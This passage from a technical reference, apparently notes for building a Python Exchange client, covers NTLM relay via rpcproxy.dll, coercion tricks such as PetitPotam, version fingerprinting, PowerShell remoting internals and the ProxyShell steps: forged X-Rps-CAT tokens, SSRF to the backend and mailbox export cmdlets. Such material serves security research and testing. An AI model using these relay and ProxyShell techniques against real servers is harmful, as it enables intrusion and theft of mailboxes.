  on the backend `:135`, reachable only through the proxy) and run ROPs.

### 8.3 NTLM relay considerations

Mechanism: because the proxy authenticates only the **outer HTTP channel** and then opens an
authenticated RPC connection to the backend as that identity, an attacker who terminates a victim's
NTLM handshake at `rpcproxy.dll` holds the session key and can therefore produce correctly
signed/sealed RPC PDUs — the usual "relay dies at session security" objection does **not** apply,
provided the attacker is the NTLM server (full handshake, not a pass-through).[^1]

Caveats that decide whether it is worth building:

1. The relay window is only as long as the coerced authentication stays alive; RPC/HTTP is a
   long-lived channel, so this is favourable.
2. You must implement the RPC/HTTP handshake **and** enough MS-RPC/ROP to do something useful
   (`RopConnect`/`RopOpenFolder`/`RopGetPropertiesSpecific`), or tunnel an existing RPC client through
   it. No mainstream public tool ships a complete EMSMDB-over-HTTP ROP stack; `ntlmrelayx.py` has no
   RPC/HTTP target module.[^2]
3. Cheaper relay targets on the same box give more per unit of work: `/EWS/Exchange.asmx` (→ mailbox
   read/send as the victim), `/ecp/` (→ admin if the victim is an Exchange admin), `/mapi/emsmdb`
   (Connect only), and LDAP/ADCS for the classic PrivExchange/ESC8 chains `[O]`.
4. Coercion primitives that produce a machine/user NTLM auth to the CAS: PrinterBug
   (`MS-RPRN`), `PetitPotam` (`MS-EFSRPC`), `DFSCoerce` (`MS-DFSNM`), `ShadowCoerce`
   (`MS-FSRVP`). `[O]`

Validation without relay: `POST` to `/rpc/rpcproxy.dll?mail.contoso.com:6001` with
`Authorization: NTLM <type1>` should answer `401` with `WWW-Authenticate: NTLM <challenge>`; a `404`
means the `/rpc` vdir is absent, `403` means the RPC Proxy is installed but the target/port is not
permitted by `RpcProxy` policy (`RPCProxy` allows only the ports listed in the
`ValidPorts`/`ExchangeServers` registry policy). `[O]`

[^1]: Mechanism reasoning; not a claim that a public, working relay-to-EMSMDB tool exists.
[^2]: Verified absence as of this writing: Metasploit's Exchange modules implement EWS/ECP/MAPI-Connect
    only, and Impacket's `ntlmrelayx` target list has no rpcproxy/EMSMDB-over-HTTP client.

---

## 9. Version mapping and detection

### 9.1 Build → product

Major/minor mapping (`[V]` Learn "Exchange Server build numbers and release dates"):

| Major.Minor | Product |
|---|---|
| `15.2.2562.x` | Exchange Server SE (Subscription Edition) |
| `15.2.1748.x`, `15.2.1544.x`, `15.2.1258.x`, … `15.2.221.x` | Exchange Server 2019 (CU15 … RTM) |
| `15.1.2507.x`, `15.1.2375.x`, … `15.1.225.x` | Exchange Server 2016 (CU23 … RTM) |
| `15.0.1497.x`, `15.0.1473.x`, … `15.0.516.x` | Exchange Server 2013 (CU23 … RTM) |
| `14.3.x` / `14.2.x` / `14.1.x` | Exchange Server 2010 SP3 / SP2 / SP1 |
| `8.x` | Exchange Server 2007 |

Landmark builds worth hard-coding (used constantly in practice):

| Build | Meaning |
|---|---|
| `15.0.516.32` | 2013 RTM |
| `15.0.847.32` | 2013 SP1 |
| `15.0.1497.2` | 2013 CU23 (last) |
| `15.1.225.42` | 2016 RTM |
| `15.1.2507.6` | 2016 CU23 (last) — the `/owa/15.1.2507/...` path you will see most often |
| `15.2.221.12` | 2019 RTM |
| `15.2.1258.12` | 2019 CU13 |
| `15.2.1544.4` | 2019 CU14 |
| `15.2.1748.10` | 2019 CU15 |
| `15.2.2562.17` | Exchange SE RTM |

ProxyLogon-era builds (for CVE triage): `15.0.1497.2`, `15.1.2176.2` (CU19), `15.2.792.3` (CU8) etc.
were the vulnerable baselines; patched builds are the `…SU` rows in the same table.

### 9.2 Detection techniques, best → worst

1. **`X-OWA-Version` response header** on `GET /owa/` — exact 4-part build, no auth, no body parsing.
   `[V]`/`[O]`
2. **`ServerVersionInfo` SOAP header** from any EWS call (`MajorVersion`/`MinorVersion`/
   `MajorBuildNumber`/`MinorBuildNumber`/`Version`). Needs auth for most ops but the header is present
   on error responses too. `[V]`
3. **Autodiscover `Protocol/ServerVersion`** (e.g. `15.1.2507.6`) — often available to a
   partially-authenticated or anonymous request. `[V]`
4. **`MS-Server-ActiveSync` on `OPTIONS`** — e.g. `15.1.2507.6`; unauthenticated on most deployments.
   `[V]`
5. **ECP ClickOnce manifest** —
   `GET /ecp/Current/exporttool/microsoft.exchange.ediscovery.exporttool.application` →
   `<assemblyIdentity … version="15.1.2507.6"/>`; fall back to
   `/ecp/<major.minor.build>/exporttool/…` brute force. `[S]`
6. **OWA static path in HTML** — `/owa/auth/<build>/…` or `/owa/<build>/…` (regex
   `(\d+\.\d+\.\d+)`). Coarse (drops the 4th field). `[S]`
7. **MAPI/HTTP `X-ServerApplication`** response header. `[V]`
8. **IIS/ASP.NET banners** — `Server: Microsoft-IIS/10.0`, `X-AspNet-Version`, `X-Powered-By`. Only
   narrows to OS/IIS, not Exchange CU. `[O]`
9. **Behavioural fingerprinting** — `ErrorInvalidServerVersion` vs `ErrorIncorrectSchemaVersion` when
   sending a `RequestServerVersion` higher than the server supports; presence/absence of
   `archiveinbox`; `FindPeople` support (2013+) vs `ErrorInvalidOperation`. `[V]`
10. **Error pages** — Exchange's `/owa/` 500/`ASP.NET` yellow-screen and `/ecp/` `<customErrors>`
    pages occasionally embed assembly versions; unreliable across CUs. `[?]`

Consistency check across sources (do this — headers can be rewritten by reverse proxies):
`X-OWA-Version` vs EWS `ServerVersionInfo` vs `MS-Server-ActiveSync` vs `/ecp/...application`
should agree on `15.x.y`. A mismatch usually means a load balancer in front of a mixed-CU DAG.

---

## 10. Exchange PowerShell remoting

### 10.1 Endpoint and documented usage

`[V]` Learn "Connect to Exchange servers using remote PowerShell":

```powershell
$UserCredential = Get-Credential
$Session = New-PSSession -ConfigurationName Microsoft.Exchange `
                         -ConnectionUri http://<ServerFQDN>/PowerShell/ `
                         -Authentication Kerberos -Credential $UserCredential
Import-PSSession $Session -DisableNameChecking
```

- `http://<ServerFQDN>/PowerShell/` is the documented URI; the docs explicitly note HTTP is used
  because *"the session is encrypted by the Kerberos token in the payload"*. `https://<host>/PowerShell/`
  also exists and is used when only Basic auth is available (Basic **requires** HTTPS). `[V]`
- Port 80 (or 443) must be reachable; the endpoint is an IIS vdir (`PowerShell`) hosting
  `System.Management.Automation` remoting over **WSMan**. `[V]`
- `-ConfigurationName Microsoft.Exchange` selects the Exchange session configuration, which maps to
  the WSMan `ResourceURI` below. `[V]`
- `-Authentication` values: `Kerberos` (default/only for HTTP), `Negotiate`, `Basic` (HTTPS only),
  `CredSSP` (rare). `[V]`
- Access is gated by `Set-User -RemotePowerShellEnabled $false` and by RBAC; SYSTEM/no-mailbox
  callers fail because the backend cmdlet proxy needs a mailbox context. `[O]`

### 10.2 Wire format (WSMan + PSRP)

`[S]` Metasploit `proxy_maybe_shell.rb` / `exchange_proxyshell_rce.rb`, `[O]` WinRM gem defaults:

```
POST /PowerShell/ HTTP/1.1
Content-Type: application/soap+xml;charset=UTF-8
Authorization: Negotiate <SPNEGO token>
```

SOAP envelope carries WS-Addressing + WSMan headers:

| Element | Value |
|---|---|
| `wsa:To` | `http://<host>/PowerShell/` (ProxyShell rewrote it to `http://127.0.0.1/PowerShell/` when SSRF-ing the backend) |
| `wsa:Action` | `http://schemas.xmlsoap.org/ws/2004/09/transfer/Create` (then `…/wsman/1/wsman/Command`, `…/Delete`, `…/Signal`) |
| `wsman:ResourceURI` (mustUnderstand) | `http://schemas.microsoft.com/powershell/Microsoft.Exchange` |
| `wsman:OperationTimeout` | `PT60S` etc. |
| `wsman:OptionSet` | `protocolversion` = `2.3` (PSRP), `WINRS_*` options |
| body | PSRP messages (`Create`/`Command`/`Send`/`Receive`) |

Namespaces used by the WinRM gem: `http://schemas.xmlsoap.org/ws/2004/08/addressing` (addressing),
`http://schemas.dmtf.org/wbem/wsman/1/wsman.xsd` (WSMan DMTF),
`http://schemas.microsoft.com/wbem/wsman/1/wsman.xsd` (WSMan MSFT).

PSRP (`protocolversion=2.3`) payloads are fragmented; the WinRM gem's default fragment size is
`WinRM::PSRP::MessageFragmenter::DEFAULT_BLOB_LENGTH` (153 600 bytes) and each fragment is sent as a
separate `Send`/`Receive` on the same shell. `[S]`

### 10.3 How ProxyShell / PEAS-style tooling reaches it

`[S]` Metasploit `exchange_proxyshell_rce.rb` + `proxy_maybe_shell.rb`:

1. Obtain a **Common Access Token** (`X-Rps-CAT`): a serialized `CommonAccessToken` built from a
   target SID, injected as `X-Rps-CAT=<urlencoded token>` on a request routed to `/PowerShell/`.
   The backend module (`RemotePowershellBackendCmdletProxyModule.OnAuthenticateRequest`) reads
   `X-CommonAccessToken` header first and falls back to `CommonAccessTokenFromUrl(...)` →
   `LiveIdBasicAuthModule.GetNameValueCollectionFromUri(uri).Get("X-Rps-CAT")`, then
   `CommonAccessToken.Deserialize(...)`. `[O]` Orange Tsai
2. Probe: `GET /PowerShell/?X-Rps-CAT=<token>` expecting `200`. `[S]`
3. Drive WinRM with the SSRF transport: endpoint `https://<host>/PowerShell/`, `wsa:To` rewritten to
   `http://127.0.0.1/PowerShell/`, `ResourceURI` forced to
   `http://schemas.microsoft.com/powershell/Microsoft.Exchange`, and every request suffixed with
   `?X-Rps-CAT=<token>`. `[S]`
4. Run cmdlets (`New-ManagementRoleAssignment -Role "Mailbox Import Export" -User …`,
   `New-MailboxExportRequest`, `Search-Mailbox`, `Remove-MailboxExportRequest`). `[S]`

For a normal (non-exploit) Python implementation, the sane path is `pywinrm`
(`winrm.Session("http://host/PowerShell/", auth=("user","pass"), transport="kerberos")`) — but note
`pywinrm` targets plain WinRM and you must override `ResourceURI`/`ConfigurationName` to
`Microsoft.Exchange`; `pypsrp` gives you PSRP over WSMan with the same override:
`Client("https://host/PowerShell/", username=..., password=..., ssl=False, auth="kerberos")` plus
`WSMan(..., resource_uri="http://schemas.microsoft.com/powershell/Microsoft.Exchange")`.
`[O]`

### 10.4 Detecting the endpoint

```
GET /PowerShell/            -> 401 + WWW-Authenticate: Negotiate  (Kerberos available, endpoint live)
GET /PowerShell/            -> 403                              (vdir exists, RemotePowerShell disabled for you)
GET /PowerShell/            -> 404                              (vdir removed — `Remove-PowerShellVirtualDirectory`)
```

`OPTIONS`/`GET` with no auth will not reveal the Exchange version; use §9 techniques instead. `[O]`

---

## 11. Cross-cutting notes for the Python implementation

1. **TLS**: Exchange deployments are overwhelmingly self-signed or internal-CA. Every tool in this
   space disables verification (`verify=False`). If you must verify, pin the SHA-256 fingerprint and
   match `CertPrincipalName` from Autodiscover.
2. **HTTP stack**: `requests` + `requests_ntlm` covers Basic/NTLM; `requests-gssapi` for Kerberos;
   `urllib3` `Retry` for `ErrorServerBusy`. Allow non-standard methods (`RPC_IN_DATA`,
   `RPC_OUT_DATA`) and `HTTP 241` (proxyLogon) — `requests` will happily return them, but do not
   assume `r.ok` (it is False for 241).
3. **Connection reuse**: NTLM pins to a connection. Use `requests.Session` with an `HTTPAdapter`
   (`pool_maxsize`) and never mix authenticated and unauthenticated calls on one session.
4. **XML**: build with `lxml`/`xml.etree` and *explicit namespace prefixes*; never string-concatenate
   user data into SOAP (mailbox addresses end up in `X-AnchorMailbox`, `<t:EmailAddress>`, and the
   Autodiscover JSON query string — three different escaping contexts).
5. **Rate/size limits**: EWS `maxRequestLength` (~35 MB default) bounds batch sizes; `ExportItems`
   and `GetItem` batches of ~50–100 ids are safe; `FindItem` caps at 512 bytes per streamable
   property; `SyncFolderItems` caps at 512 changes.
6. **Error model**: EWS returns `HTTP 200` with `ResponseClass="Error"` per message — always check
   `m:ResponseCode`, not the HTTP status. Common codes: `ErrorAccessDenied`,
   `ErrorImpersonateUserDenied`, `ErrorInvalidCredentials` (never returned — a wrong password is a
   `401`), `ErrorMailboxStoreUnavailable` (503), `ErrorServerBusy` (with `BackOffMilliseconds`),
   `ErrorInvalidSyncStateData`, `ErrorInvalidChangeKey`, `ErrorItemNotFound`,
   `ErrorInvalidServerVersion`.
7. **Time**: EWS is UTC-centric; always send `Z`-suffixed `xsd:dateTime` or a `TimeZoneContext`, and
   remember `FindItem` sort/filter on `DateTimeReceived` is UTC.
8. **Logging hygiene**: 401 bodies and `X-DiagInfo`/`X-FEServer` responses identify the backend —
   capture them, they are the fastest way to map a DAG.

---
